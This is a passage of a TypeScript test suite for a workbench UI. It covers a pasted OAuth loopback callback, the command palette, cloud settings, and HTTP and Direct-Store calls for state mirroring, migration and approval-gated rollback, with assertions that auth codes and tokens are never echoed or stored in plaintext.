      assert.equal(dsOps[1]!.PutNode!.body['door'], 'one_way');
      assert.deepEqual(dsOps[2]!.PutEdge, { src: dsOps[1]!.PutNode!.id, dst: 'agent:lead', kind: 'assigned_to' });
    } finally {
      g['__impDirectStoreConfig'] = prevDs;
    }

    // HTTP submitAuthCallback scrubs echoed error messages.
    const httpClient = createImpClient({
      baseUrl: '',
      fetch: async (input, init) => {
        assert.equal(String(input), '/api/plugins/claude/setup/auth/callback');
        assert.equal(init?.method, 'POST');
        return new Response(JSON.stringify({ error: `rejected ${code} ${state}` }), { status: 400, headers: { 'content-type': 'application/json' } });
      },
    });
    const httpPApi = provMod.createHttpProviderSetupApi(httpClient);
    await assert.rejects(
      () => httpPApi.submitAuthCallback!('claude', { session_id: 'auth_1', callback_url: pasted, confirmed: true }),
      (err: Error) => !err.message.includes(code) && !err.message.includes(state),
    );
  });

  it('7. renders Path C paste UI in mountProviderOnboarding, clears input, and never echoes code/state', async () => {
    const fdoc = new FakeDocument();
    const prevDoc = g['document'];
    g['document'] = fdoc;
    const ac = new AbortController();
    const code = 'UI_SECRET_CODE_88';
    const state = 'UI_STATE_12345678';
    const pasted = `http://127.0.0.1:54545/callback?code=${code}&state=${state}`;
    try {
      const sec = fdoc.createElement('section');
      fdoc.body.append(sec);
      const report: ProviderSetupReport = {
        plugin: 'claude',
        enabled: true,
        has_setup: true,
        is_harness_provider: true,
        state: 'needs_auth',
        checked_at_ms: 1,
        cli_access: { declared: true, authenticated: false, has_login: true, has_device_login: false, has_logout: false },
        api_access: { declared: false, configured: false, has_stored_key: false, has_env_key: false },
      } as ProviderSetupReport;
      let submitCount = 0;
      provMod.mountProviderOnboarding(sec as unknown as HTMLElement, {
        api: {
          async listSetup() { return { plugins: [report] }; },
          async putSecret() { throw new Error('unused'); },
          async verifySetup() { throw new Error('unused'); },
          async togglePlugin() {},
          async startAuth() {
            return {
              ok: true,
              plugin: 'claude',
              session: {
                session_id: 'auth_99',
                plugin: 'claude',
                action: 'login',
                effective_action: 'login',
                state: 'awaiting_callback',
                command: 'claude auth login',
                started_at_ms: 1,
                updated_at_ms: 1,
                expires_at_ms: Date.now() + 60_000,
                challenge: {
                  verification_url: 'https://auth.example/authorize',
                  callback_mode: 'loopback_url',
                  expected_callback_origin: 'http://localhost:54545',
                  expected_callback_path: '/callback',
                  remaining_attempts: 3,
                },
              },
            };
          },
          async submitAuthCallback(_p, req) {
            submitCount++;
            assert.equal(req.callback_url, pasted);
            if (submitCount === 1) {
              throw Object.assign(new Error(`mismatch ${code} ${state}`), { status: 400, remaining_attempts: 2 });
            }
            return {
              ok: true,
              plugin: 'claude',
              message: 'Verified',
              setup: { ...report, state: 'ready', cli_access: { ...report.cli_access!, authenticated: true } },
            };
          },
        },
        getFilter: () => ({ query: '', modifiedOnly: false, section: 'providers' }),
        isOffline: () => false,
        setEnabled: async () => true,
        signal: ac.signal,
      });
      await flush(20);
      byAction(sec, 'toggle-provider-guide')?.click();
      await flush(10);
      // Sign-in is reversible (two-way): starts directly without a one-way confirm gate.
      byAction(sec, 'cli-sign-in')!.click();
      await flush(20);
      assert.equal(findAll(fdoc.body, (n) => n.localName === 'imp-confirm-gate').length, 0);

      const cbInp = byPart(sec, 'auth-callback-input')!;
      assert.ok(cbInp, 'Path C callback input must render');
      assert.equal(cbInp.type, 'password');
      assert.equal(cbInp.dataset['impSecret'], '1');
      cbInp.value = pasted;
      cbInp.dispatchEvent({ type: 'imp-input' });
      assert.equal(byPart(sec, 'auth-callback-hint')?.textContent, 'Matches localhost:54545/callback');
      assert.equal(sec.textContent.includes(code), false);
      assert.equal(sec.textContent.includes(state), false);

      // 1st submit: server error echoed -> scrubbed, input cleared, remaining_attempts decremented to 2.
      byAction(sec, 'submit-auth-callback')!.click();
      await flush(20);
      assert.equal(submitCount, 1);
      assert.equal(sec.textContent.includes(code), false);
      assert.equal(sec.textContent.includes(state), false);
      assert.equal(byPart(sec, 'auth-callback-input')?.value, '');
      assert.ok(byPart(sec, 'auth-callback-attempts')?.textContent.includes('2 attempts remaining'));

      // 2nd submit: completes & clears challenge.
      const cbInp2 = byPart(sec, 'auth-callback-input')!;
      cbInp2.value = pasted;
      byAction(sec, 'submit-auth-callback')!.click();
      await flush(20);
      assert.equal(submitCount, 2);
      assert.equal(byPart(sec, 'auth-callback-box'), undefined);
      assert.ok(byPart(sec, 'auth-notice')?.textContent.includes('Verified'));
      assert.equal(sec.textContent.includes(code), false);
    } finally {
      ac.abort();
      g['document'] = prevDoc;
    }
  });

  it('8. registers Command Palette items, matchesCloudFilter, and enforces lazy/hygiene gates (T-CLOUD-14)', () => {
    const fired: string[] = [];
    const all = omniboxMod.buildCloudCommandItems('', (a) => fired.push(a));
    const labels = all.map((i) => i.label);
    for (const req of [
      'Set up on Cloud (Free Tier)',
      'Cloud & Migration Settings',
      'Check Cloud Health & Parity',
      'Cloud: Connect Cloud Target',
      'Cloud: Start Live State Mirror',
      'Cloud: Cutover to Mirrored Target',
      'Cloud: Roll Back State Migration',
      'Cloud: Authenticate Provider',
    ]) {
      assert.ok(labels.includes(req), `missing command palette item: ${req}`);
    }
    assert.equal(all.find((i) => i.id === 'cloud-cmd:cutover')?.door, 'one-way');
    assert.equal(all.find((i) => i.id === 'cloud-cmd:rollback')?.door, 'one-way');
    assert.equal(all.find((i) => i.id === 'cloud-cmd:mirror')?.door, 'one-way');
    const parityHits = omniboxMod.buildCloudCommandItems('sha-256', (a) => fired.push(a));
    assert.ok(parityHits.some((i) => i.id === 'cloud-cmd:parity'));
    parityHits[0]!.onSelect!();
    assert.ok(fired.length === 1);

    assert.equal(settingsMod.CLOUD_SECTION_ID, 'cloud');
    assert.equal(settingsMod.matchesCloudFilter('', false, 'cloud'), true);
    assert.equal(settingsMod.matchesCloudFilter('egress', false, ''), true);
    assert.equal(settingsMod.matchesCloudFilter('', true, 'cloud'), false);
    assert.equal(settingsMod.matchesCloudFilter('', false, 'appearance'), false);

    // Lazy boundary in built dist/.
    const shellDist = readFileSync(resolve(WB_UI, 'dist/shell.js'), 'utf8');
    const settingsDist = readFileSync(resolve(WB_UI, 'dist/settings.js'), 'utf8');
    assert.equal(/^import\s+.*cloud_(?:launcher|settings)/m.test(shellDist), false, 'shell.js must not statically import cloud chunks');
    assert.equal(/^import\s+.*cloud_(?:launcher|settings)/m.test(settingsDist), false, 'settings.js must not statically import cloud chunks');
    assert.ok(/import\(['"]\.\/cloud_launcher\.js['"]\)/.test(shellDist), 'shell.js must lazily import cloud_launcher.js');
    assert.ok(/import\(['"]\.\/cloud_launcher\.js['"]\)/.test(settingsDist), 'settings.js must lazily import cloud_launcher.js');

    // Static hygiene on new module + centralized UI fallback pack (single chunk, 0 include-macro ratchet bump).
    for (const file of ['cloud_launcher.ts']) {
      const src = readFileSync(resolve(WB_UI, file), 'utf8');
      assert.equal(/\b(?:innerHTML|outerHTML|insertAdjacentHTML|document\.write)\b/.test(src), false, `${file}: unsafe HTML sink`);
      assert.equal(/createElement\(\s*['"](?:dialog|select|option)['"]\s*\)/.test(src), false, `${file}: raw dialog/select`);
      assert.equal(/#[0-9a-fA-F]{3,8}\b/.test(src), false, `${file}: raw hex color`);
      assert.equal(/\b(?:rgba?|hsla?)\s*\(/.test(src), false, `${file}: raw rgb/hsl color`);
      assert.equal(/!important|\b100vw\b/.test(src), false, `${file}: forbidden !important/100vw`);
      assert.equal(/\blocalStorage\s*\./.test(src), false, `${file}: must not touch localStorage`);
      assert.equal(/\bsetInterval\s*\(/.test(src), false, `${file}: must not use setInterval`);
      assert.equal(/(?<!\/api\/)(?:packages|plugins)\/(?!workbench)/.test(src), false, `${file}: cross-plugin reference`);
      assert.equal(/var\(--imp-on-accent\)/.test(src), false, `${file}: undefined --imp-on-accent token`);
      assert.ok(src.includes('var(--imp-accent-fg)'), `${file}: CTA uses --imp-accent-fg`);
      assert.ok(src.includes('var(--imp-accent-text)'), `${file}: link uses --imp-accent-text`);
      assert.equal(src.includes('max-width:48rem'), false, `${file}: must use 767.98px seam, not 48rem`);
      assert.ok(src.includes('max-width:767.98px'), `${file}: uses 767.98px mobile seam`);
      assert.ok(src.includes('any-pointer:coarse'), `${file}: decouples coarse touch sizing`);
      assert.equal(/\.imp-wb-cloud\[hidden\]/.test(src), false, `${file}: redundant [hidden] rule pruned`);
    }
    const packRs = readFileSync(
      resolve(WB_UI, '../../../clients/web/embedded_assets/src/plugins/workbench.rs'),
      'utf8',
    );
    assert.ok(
      packRs.includes('"ui/dist/cloud_launcher.js"') &&
        packRs.includes('include_bytes!("../../../../../packages/workbench/ui/dist/cloud_launcher.js")'),
    );
    assert.ok(
      packRs.includes('"ui/layouts/default.layout.json"') &&
        packRs.includes('include_bytes!("../../../../../packages/workbench/ui/layouts/default.layout.json")'),
    );
  });

  it('9. verifies 0 B swap neutral meter, error-without-loading, aria-expanded + focus restore, imp-action & <= 1 primary CTA', async () => {
    const fdoc = new FakeDocument();
    const host = fdoc.createElement('div');
    fdoc.body.append(host);
    const ac = new AbortController();

    // Error state: shows cloud-health-error and 0 'Loading instance health…' text.
    cloudSettings.mountCloudSettings(host as unknown as HTMLElement, {
      api: {
        async getHealth() { throw new Error('Backend offline (503)'); },
        async probeTarget() { throw new Error('unused'); },
        async connectTarget() { throw new Error('unused'); },
        async getMirrorStatus() { return null; },
        async startMirror() { throw new Error('unused'); },
        async stopMirror() { return null; },
        async planMigration() { return {}; },
        async cutoverMigration() { throw new Error('unused'); },
        async rollbackMigration() { throw new Error('unused'); },
      },
      signal: ac.signal,
    });
    await flush(20);
    assert.ok(byPart(host, 'cloud-health-error'));
    assert.equal(byPart(host, 'cloud-health-card')?.textContent.includes('Loading instance health'), false);
    assert.equal(
      findAll(host, (n) => n.localName === 'imp-button' && n.variant === 'primary').map((b) => b.dataset['action']).join(','),
      'connect-cloud-target',
      'idle Settings has exactly 1 primary CTA (Connect Target)',
    );
    ac.abort();

    // 0 B swap neutral meter + toggle-launcher-cards aria-expanded + focus restore via imp-action.
    const host2 = fdoc.createElement('div');
    fdoc.body.append(host2);
    const ac2 = new AbortController();
    cloudSettings.mountCloudSettings(host2 as unknown as HTMLElement, {
      api: {
        async getHealth() {
          return makeHealth({ swap_total_bytes: 0, swap_used_bytes: 0, swap_free_bytes: 0, zram_active: false });
        },
        async probeTarget(u) { return { target_url: u, ready: true, readyz_status: 200, hello_status: 200, store_ok: true, instance_id: 'i1', store_uid: 's1' }; },
        async connectTarget(req) { return { target_url: req.target_url, instance_id: 'i1', store_uid: 's1', secret_key: 'k', connected_at_utc: '2026-12-28T06:00:00Z' }; },
        async getMirrorStatus() { return null; },
        async startMirror() { throw new Error('unused'); },
        async stopMirror() { return null; },
        async planMigration() { return {}; },
        async cutoverMigration() { throw new Error('unused'); },
        async rollbackMigration() { throw new Error('unused'); },
      },
      signal: ac2.signal,
    });
    await flush(20);
    const swapTile = byPart(host2, 'cloud-meter-swap')!;
    const swapMeter = findAll(swapTile, (n) => n.localName === 'imp-meter')[0]!;
    assert.equal(swapMeter.format, 'percent');
    assert.equal(swapMeter.tone, 'neutral');
    assert.equal(swapMeter.warnAt, undefined);
    assert.equal(swapMeter.dangerAt, undefined);

    const toggle = byAction(host2, 'toggle-launcher-cards')!;
    assert.equal(toggle.getAttribute('aria-expanded'), 'false');
    toggle.focus();
    toggle.dispatchEvent({ type: 'imp-action', target: toggle, detail: { id: 'toggle-launcher-cards', modality: 'keyboard' } });
    const toggleAfterOpen = byAction(host2, 'toggle-launcher-cards')!;
    assert.equal(toggleAfterOpen.getAttribute('aria-expanded'), 'true');
    assert.equal(fdoc.activeElement, toggleAfterOpen, 'focus restored to toggle-launcher-cards after expand');
    toggleAfterOpen.dispatchEvent({ type: 'imp-action', target: toggleAfterOpen, detail: { id: 'toggle-launcher-cards', modality: 'keyboard' } });
    const toggleAfterClose = byAction(host2, 'toggle-launcher-cards')!;
    assert.equal(toggleAfterClose.getAttribute('aria-expanded'), 'false');
    assert.equal(fdoc.activeElement, toggleAfterClose, 'focus restored to toggle-launcher-cards after collapse');

    // Connect target promotes Start Live Mirror to the sole primary CTA.
    const inp = byPart(host2, 'cloud-settings-target-input')!;
    inp.value = 'https://imp.example.ts.net';
    byAction(host2, 'connect-cloud-target')!.click();
    await flush(20);
    assert.deepEqual(
      findAll(host2, (n) => n.localName === 'imp-button' && n.variant === 'primary').map((b) => b.dataset['action']),
      ['start-live-mirror'],
    );
    ac2.abort();
  });

  it('10. routes every createHttpCloudLauncherApi & createHttpCloudSettingsApi action over HTTP and Direct-Store with payloads, DOM transitions & errors', async () => {
    const diskManifest = JSON.parse(readFileSync(resolve(REPO_ROOT, 'tools/deploy/cloud/manifest.json'), 'utf8')) as Record<string, unknown>;
    const jsonResp = (body: unknown, status = 200): Response =>
      new Response(JSON.stringify(body), { status, headers: { 'content-type': 'application/json' } });

    // --- Part A: HTTP transport (all launcher + settings endpoints, errors, and live DOM wiring) ---
    const httpReqs: Array<{ url: string; method: string; body?: Record<string, unknown> }> = [];
    let failHttpPath = '';
    const sseListeners = new Map<string, Array<(ev: Event) => void>>();
    let sseClosed = false;
    const httpClient = createImpClient({
      baseUrl: '',
      fetch: async (input, init) => {
        const url = String(input);
        const method = (init?.method ?? 'GET').toUpperCase();
        const body = typeof init?.body === 'string' ? JSON.parse(init.body) as Record<string, unknown> : undefined;
        httpReqs.push({ url, method, ...(body ? { body } : {}) });
        if (failHttpPath && url === failHttpPath) {
          return jsonResp({ error: `boom on ${url}`, code: 'E_CLOUD_FAIL' }, 502);
        }
        if (url === '/api/cloud/catalog' && method === 'GET') return jsonResp(diskManifest);
        if (url === '/api/cloud/targets/probe' && method === 'POST') {
          return jsonResp({
            target_url: body?.['target_url'],
            ready: true,
            readyz_status: 200,
            hello_status: 200,
            store_ok: true,
            instance_id: 'inst-http-1',
            store_uid: 'uid-http-1',
          });
        }
        if (url === '/api/cloud/targets/connect' && method === 'POST') {
          return jsonResp({
            target_url: body?.['target_url'],
            instance_id: 'inst-http-1',
            store_uid: 'uid-http-1',
            secret_key: 'cloud.target.inst-http-1',
            connected_at_utc: '2026-12-30T00:00:00Z',
          });
        }
        if (url === '/api/cloud/health' && method === 'GET') return jsonResp(makeHealth());
        if (url === '/api/cloud/health' && method === 'PATCH') return jsonResp(makeHealth({ zram_active: true }));
        if (url.startsWith('/api/state/mirror') && method === 'GET') return jsonResp(makeMirror({ mirror_id: 'mir-http-1' }));
        if (url === '/api/state/mirror/stop' && method === 'POST') return jsonResp(makeMirror({ mirror_id: 'mir-http-1', phase: 'stopped' }));
        if (url === '/api/state/migrate' && method === 'GET') return jsonResp({ phase: 'planned', target_url: 'https://imp.example.ts.net' });
        if (url === '/api/state/migrate/plan' && method === 'POST') {
          return jsonResp({ ready: true, target_url: body?.['target_url'], estimated_bytes: 4096, secrets: body?.['secrets'] });
        }
        if (url === '/api/state/migrate/rollback' && method === 'POST') {
          return jsonResp({ ok: true, status: 'rolled_back', manifest: body?.['manifest'], read_only_fenced: false });
        }
        return jsonResp({ error: `unexpected ${method} ${url}` }, 404);
      },
      createEventSource: () => ({
        addEventListener(name: string, fn: (ev: Event) => void) {
          const list = sseListeners.get(name) ?? [];
          list.push(fn);
          sseListeners.set(name, list);
        },
        removeEventListener() {},
        close() { sseClosed = true; },
      }) as unknown as EventSource,
    });

    const httpApi = cloudSettings.createHttpCloudSettingsApi(httpClient, { ssePath: '/api/events?cloud=1' });
    const sig = new AbortController().signal;

    const cat = await httpApi.getCatalog!(sig);
    assert.equal(cat.schema_version, diskManifest['schema_version']);
    assert.equal(httpReqs.at(-1)?.url, '/api/cloud/catalog');
    assert.equal(httpReqs.at(-1)?.method, 'GET');

    const probe = await httpApi.probeTarget('https://imp.example.ts.net', sig);
    assert.equal(probe.instance_id, 'inst-http-1');
    assert.deepEqual(httpReqs.at(-1), {
      url: '/api/cloud/targets/probe',
      method: 'POST',
      body: { target_url: 'https://imp.example.ts.net' },
    });

    const conn = await httpApi.connectTarget({
      target_url: 'https://imp.example.ts.net',
      expected_instance_id: 'inst-http-1',
      expected_store_uid: 'uid-http-1',
      label: 'Prod',
      pairing_token: 'PAIR_HTTP_ONLY',
    }, sig);
    assert.equal(conn.store_uid, 'uid-http-1');
    assert.equal(httpReqs.at(-1)?.url, '/api/cloud/targets/connect');
    assert.equal(httpReqs.at(-1)?.body?.['label'], 'Prod');
    assert.equal(httpReqs.at(-1)?.body?.['pairing_token'], 'PAIR_HTTP_ONLY');

    const health = await httpApi.getHealth(sig);
    assert.equal(health.schema_version, makeHealth().schema_version);
    assert.deepEqual(httpReqs.at(-1), { url: '/api/cloud/health', method: 'GET' });
    const patched = await httpApi.patchHealth!(
      { max_concurrent_agents: 2 } as unknown as Parameters<NonNullable<typeof httpApi.patchHealth>>[0],
      sig,
    );
    assert.equal(patched.zram_active, true);
    assert.deepEqual(httpReqs.at(-1), { url: '/api/cloud/health', method: 'PATCH', body: { max_concurrent_agents: 2 } });

    const mir = await httpApi.getMirrorStatus({ verifyDigest: true, mirrorId: 'mir-http-1' }, sig);
    assert.equal(mir?.mirror_id, 'mir-http-1');
    assert.equal(httpReqs.at(-1)?.url, '/api/state/mirror?verify_digest=true&mirror_id=mir-http-1');

    const stopped = await httpApi.stopMirror('mir-http-1', sig);
    assert.equal(stopped?.phase, 'stopped');
    assert.deepEqual(httpReqs.at(-1), { url: '/api/state/mirror/stop', method: 'POST', body: { mirror_id: 'mir-http-1' } });
    await httpApi.stopMirror(undefined, sig);
    assert.deepEqual(httpReqs.at(-1), { url: '/api/state/mirror/stop', method: 'POST', body: {} });

    const mig = await httpApi.getMigrationStatus!(sig);
    assert.equal(mig?.status, 'planned');

    const plan = await httpApi.planMigration({ target_url: 'https://imp.example.ts.net', secrets: 'skip' }, sig);
    assert.equal((plan as Record<string, unknown>)['estimated_bytes'], 4096);
    assert.deepEqual(httpReqs.at(-1), {
      url: '/api/state/migrate/plan',
      method: 'POST',
      body: { target_url: 'https://imp.example.ts.net', secrets: 'skip' },
    });

    const rbParams = { manifest: '/var/lib/impromptu/backups/cutover-1/manifest.json' };
    const rbAp = await cloudSettings.computeCloudOneWayApproval(rbParams, { approvedBy: 'alice', clientOpId: 'op-rb-1' });
    const rb = await httpApi.rollbackMigration(rbParams, rbAp, sig);
    assert.equal(rb.status, 'rolled_back');
    assert.deepEqual(httpReqs.at(-1), {
      url: '/api/state/migrate/rollback',
      method: 'POST',
      body: {
        manifest: rbParams.manifest,
        approval_ref: 'confirm-gate:op-rb-1',
        params_sha256: await sha256HexCanonicalJson(rbParams),
        confirmed: true,
      },
    });

    // HTTP error propagation across catalog, probe, connect, health, stop, plan, rollback.
    for (const [path, invoke] of [
      ['/api/cloud/catalog', () => httpApi.getCatalog!(sig)],
      ['/api/cloud/targets/probe', () => httpApi.probeTarget('https://imp.example.ts.net', sig)],
      ['/api/cloud/targets/connect', () => httpApi.connectTarget({ target_url: 'https://imp.example.ts.net' }, sig)],
      ['/api/cloud/health', () => httpApi.getHealth(sig)],
      ['/api/state/mirror/stop', () => httpApi.stopMirror('mir-http-1', sig)],
      ['/api/state/migrate/plan', () => httpApi.planMigration({ target_url: 'https://imp.example.ts.net' }, sig)],
      ['/api/state/migrate/rollback', () => httpApi.rollbackMigration(rbParams, rbAp, sig)],
    ] as const) {
      failHttpPath = path;
      await assert.rejects(invoke, /502|boom/);
    }
    failHttpPath = '';

    // SSE subscription delivers parsed store_migrated event and closes on unsubscribe.
    const sseEvents: CloudSseEvent[] = [];
    const sseAc = new AbortController();
    const unsub = httpApi.subscribeEvents!((ev) => sseEvents.push(ev), sseAc.signal);
    try {
      for (const fn of sseListeners.get('store_migrated') ?? []) {
        fn({ data: JSON.stringify({ status: 'completed', target_url: 'https://imp.example.ts.net' }) } as unknown as Event);
      }
      assert.equal(sseEvents.length, 1);
      assert.equal(sseEvents[0]?.kind, 'store_migrated');
    } finally {
      unsub();
      sseAc.abort();
    }
    assert.equal(sseClosed, true);

    // Drive mountCloudSettings DOM directly against createHttpCloudSettingsApi (health + probe + connect + error).
    const fdoc = new FakeDocument();
    const domHost = fdoc.createElement('div');
    fdoc.body.append(domHost);
    const domAc = new AbortController();
    httpReqs.length = 0;
    cloudSettings.mountCloudSettings(domHost as unknown as HTMLElement, { api: httpApi, signal: domAc.signal });
    await flush(20);
    assert.ok(byPart(domHost, 'cloud-health-card'));
    assert.equal(byPart(domHost, 'cloud-health-error'), undefined);
    assert.ok(httpReqs.some((r) => r.url === '/api/cloud/health' && r.method === 'GET'));
    byPart(domHost, 'cloud-settings-target-input')!.value = 'https://imp.example.ts.net';
    byAction(domHost, 'connect-cloud-target')!.click();
    await flush(20);
    assert.ok(httpReqs.some((r) => r.url === '/api/cloud/targets/probe' && r.method === 'POST'));
    assert.ok(httpReqs.some((r) => r.url === '/api/cloud/targets/connect' && r.method === 'POST'));
    assert.equal(domHost.textContent.includes('inst-http-1'), true);
    domAc.abort();

    // --- Part B: Direct-Store transport (all cloud.* and state.* agent_command ops + fail-closed guards) ---
    const dsCmds: Array<{ op: string; door: string; params: Record<string, unknown>; ops: Array<Record<string, unknown>> }> = [];
    const dsUrls: string[] = [];
    let failDsOp = '';
    let emptyMirror = false;
    const dsClient = createImpClient({
      baseUrl: '',
      createEventSource: () => ({ addEventListener() {}, removeEventListener() {}, close() {} }) as unknown as EventSource,
      fetch: async (input, init) => {
        const url = String(input);
        dsUrls.push(url);
        const body = typeof init?.body === 'string' ? JSON.parse(init.body) as Record<string, unknown> : {};
        if (url === 'http://127.0.0.1:7710/api/v1/commit') {
          const ops = (body['ops'] as Array<Record<string, unknown>>) ?? [];
          const cmdPut = ops
            .map((o) => o['PutNode'] as { id: string; tags?: string[]; body: Record<string, unknown> } | undefined)
            .find((p) => p && (p.id.startsWith('cmd:') || p.tags?.includes('agent_command')))!;
          const op = String(cmdPut.body['op']);
          const door = String(cmdPut.body['door']);
          const params = (cmdPut.body['params'] as Record<string, unknown>) ?? {};
          dsCmds.push({ op, door, params, ops });
          if (failDsOp === op) {
            return jsonResp({
              head_seq: 77,
              nodes: [{
                id: cmdPut.id,
                tags: ['agent_command', 'status:failed', `op:${op}`],
                owner: 'host',
                body: { error: { code: 'E_CLOUD_CMD_FAILED', message: `failed ${op}` } },
                version: 2,
                updated_at: 2000,
              }],
            });
          }
          let result: unknown = {};
          if (op === 'cloud.launch_catalog') result = diskManifest;
          else if (op === 'cloud.target_probe') {
            result = { target_url: params['target_url'], ready: true, readyz_status: 200, hello_status: 200, store_ok: true, instance_id: 'inst-ds-1', store_uid: 'uid-ds-1' };
          } else if (op === 'cloud.target_connect') {
            result = { target_url: params['target_url'], instance_id: 'inst-ds-1', store_uid: 'uid-ds-1', secret_key: 'k-ds', connected_at_utc: '2026-12-30T00:00:00Z' };
          } else if (op === 'cloud.health') result = makeHealth();
          else if (op === 'state.mirror_status') result = emptyMirror ? {} : makeMirror({ mirror_id: 'mir-ds-1' });
          else if (op === 'state.mirror_stop') result = makeMirror({ mirror_id: 'mir-ds-1', phase: 'stopped' });
          else if (op === 'state.migrate_plan') result = { ready: true, target_url: params['target_url'], estimated_bytes: 8192 };
          else if (op === 'state.migrate_rollback') result = { ok: true, status: 'rolled_back' };
          return jsonResp({
            head_seq: 78,
            nodes: [{
              id: cmdPut.id,
              tags: ['agent_command', 'status:succeeded', `op:${op}`],
              owner: 'host',
              body: { result },
              version: 2,
              updated_at: 2000,
            }],
          });
        }
        return jsonResp({ error: `unexpected DS ${url}` }, 500);
      },
    });
    const dsCfg = { stores: [{ id: 'main', url: 'http://127.0.0.1:7710' }], activeStoreId: 'main' };
    dsMod.bindDirectStoreConfig(dsClient, dsCfg);
    g['__impDirectStoreConfig'] = dsCfg;
    try {
      const dsApi = cloudSettings.createHttpCloudSettingsApi(dsClient);
      const dsCat = await dsApi.getCatalog!(sig);
      assert.equal(dsCat.release_tag, diskManifest['release_tag']);
      assert.deepEqual(dsCmds.at(-1) && { op: dsCmds.at(-1)!.op, door: dsCmds.at(-1)!.door, params: dsCmds.at(-1)!.params }, {
        op: 'cloud.launch_catalog', door: 'read', params: {},
      });

      const dsProbe = await dsApi.probeTarget('https://imp.example.ts.net', sig);
      assert.equal(dsProbe.instance_id, 'inst-ds-1');
      assert.deepEqual(dsCmds.at(-1) && { op: dsCmds.at(-1)!.op, door: dsCmds.at(-1)!.door, params: dsCmds.at(-1)!.params }, {
        op: 'cloud.target_probe', door: 'read', params: { target_url: 'https://imp.example.ts.net' },
      });

      // Plaintext pairing_token / bearer_token are blocked before touching Store.
      const beforeBlocked = dsCmds.length;
      for (const secretField of [{ pairing_token: 'TOK_1' }, { bearer_token: 'TOK_2' }] as const) {
        await assert.rejects(
          () => dsApi.connectTarget({ target_url: 'https://imp.example.ts.net', ...secretField }, sig),
          (err: unknown) => (err as { code?: string; status?: number }).code === 'E_DIRECT_STORE_SECRET_BLOCKED'
            && (err as { status?: number }).status === 400,
        );
      }
      assert.equal(dsCmds.length, beforeBlocked);

      const dsConn = await dsApi.connectTarget({
        target_url: 'https://imp.example.ts.net',
        expected_instance_id: 'inst-ds-1',
        expected_store_uid: 'uid-ds-1',
        label: 'DS Prod',
      }, sig);
      assert.equal(dsConn.instance_id, 'inst-ds-1');
      assert.deepEqual(dsCmds.at(-1) && { op: dsCmds.at(-1)!.op, door: dsCmds.at(-1)!.door, params: dsCmds.at(-1)!.params }, {
        op: 'cloud.target_connect',
        door: 'two_way',
        params: {
          target_url: 'https://imp.example.ts.net',
          expected_instance_id: 'inst-ds-1',
          expected_store_uid: 'uid-ds-1',
          label: 'DS Prod',
        },
      });

      const dsHealth = await dsApi.getHealth(sig);
      assert.equal(dsHealth.schema_version, makeHealth().schema_version);
      assert.deepEqual(dsCmds.at(-1) && { op: dsCmds.at(-1)!.op, door: dsCmds.at(-1)!.door, params: dsCmds.at(-1)!.params }, {
        op: 'cloud.health', door: 'read', params: {},
      });

      const dsMir = await dsApi.getMirrorStatus({ verifyDigest: true, mirrorId: 'mir-ds-1' }, sig);
      assert.equal(dsMir?.mirror_id, 'mir-ds-1');
      assert.deepEqual(dsCmds.at(-1) && { op: dsCmds.at(-1)!.op, door: dsCmds.at(-1)!.door, params: dsCmds.at(-1)!.params }, {
        op: 'state.mirror_status', door: 'read', params: { verify_digest: true, mirror_id: 'mir-ds-1' },
      });
      emptyMirror = true;
      assert.equal(await dsApi.getMirrorStatus(undefined, sig), null);
      emptyMirror = false;

      const dsStop = await dsApi.stopMirror('mir-ds-1', sig);
      assert.equal(dsStop?.phase, 'stopped');
      assert.deepEqual(dsCmds.at(-1) && { op: dsCmds.at(-1)!.op, door: dsCmds.at(-1)!.door, params: dsCmds.at(-1)!.params }, {
        op: 'state.mirror_stop', door: 'two_way', params: { mirror_id: 'mir-ds-1' },
      });

      assert.equal(await dsApi.getMigrationStatus!(sig), null);

      const dsPlan = await dsApi.planMigration({ target_url: 'https://imp.example.ts.net', secrets: 'skip' }, sig);
      assert.equal((dsPlan as Record<string, unknown>)['estimated_bytes'], 8192);
      assert.deepEqual(dsCmds.at(-1) && { op: dsCmds.at(-1)!.op, door: dsCmds.at(-1)!.door, params: dsCmds.at(-1)!.params }, {
        op: 'state.migrate_plan', door: 'read', params: { target_url: 'https://imp.example.ts.net', secrets: 'skip' },
      });

      // One-way Direct-Store rollback requires approved_by and forwards store approval_ref.
      await assert.rejects(
        () => dsApi.rollbackMigration(rbParams, { ...rbAp, approved_by: undefined } as unknown as OneWayApprovalMeta, sig),
        (err: unknown) => (err as { code?: string; status?: number }).code === 'E_APPROVAL_REQUIRED'
          && (err as { status?: number }).status === 403,
      );
      const dsRb = await dsApi.rollbackMigration(rbParams, { ...rbAp, approval_ref: 'approval:rb-1', client_op_id: 'op-rb-ds-1' }, sig);
      assert.equal(dsRb.status, 'rolled_back');
      assert.equal(dsCmds.at(-1)?.op, 'state.migrate_rollback');
      assert.equal(dsCmds.at(-1)?.door, 'one_way');
      assert.ok(
        JSON.stringify(dsCmds.at(-1)?.ops).includes('approval:rb-1'),
        `expected approval:rb-1 in rollback commit ops: ${JSON.stringify(dsCmds.at(-1)?.ops)}`,
      );

      // Failed Direct-Store command propagates error code and renders cloud-health-error in DOM.
      failDsOp = 'cloud.health';
      const errHost = fdoc.createElement('div');
      fdoc.body.append(errHost);
      const errAc = new AbortController();
      cloudSettings.mountCloudSettings(errHost as unknown as HTMLElement, { api: dsApi, signal: errAc.signal });
      await flush(20);
      assert.ok(byPart(errHost, 'cloud-health-error')?.textContent.includes('failed cloud.health'));
      errAc.abort();

      failDsOp = 'state.mirror_stop';
      await assert.rejects(
        () => dsApi.stopMirror('mir-ds-1', sig),
        (err: unknown) => (err as { code?: string }).code === 'E_CLOUD_CMD_FAILED',
      );
      assert.equal(dsUrls.some((u) => u.includes('/api/cloud/') || u.includes('/api/state/')), false);
    } finally {
      delete g['__impDirectStoreConfig'];
    }
  });
  it('11. addresses Direct-Store cloud/state commands to agent:lead, unwraps envelopes, routes SSE, and never leaks cmd:<uuid>', async () => {
    const g = globalThis as Record<string, unknown>;
    const prevDs = g['__impDirectStoreConfig'];
    const localHealth: CloudHealthSnapshot = {
      schema_version: 1,
      sampled_at_utc: '2026-12-31T01:00:00Z',
      backend: 'sqlite',
      cloud_provider: 'unknown',
      connect_mode: 'unknown',
      ingress_mode: 'unknown',
      postgres_mode: 'local',
      free_tier_expires_months: 0,
      egress_state: 'normal',
      egress_conserve_enabled: false,
      egress_conserve_active: false,
      reboot_required: false,
      full_metrics: true,
      mem_total_bytes: 1024 * 1024 * 1024,
      mem_used_bytes: 256 * 1024 * 1024,
      swap_total_bytes: 0,
      swap_used_bytes: 0,
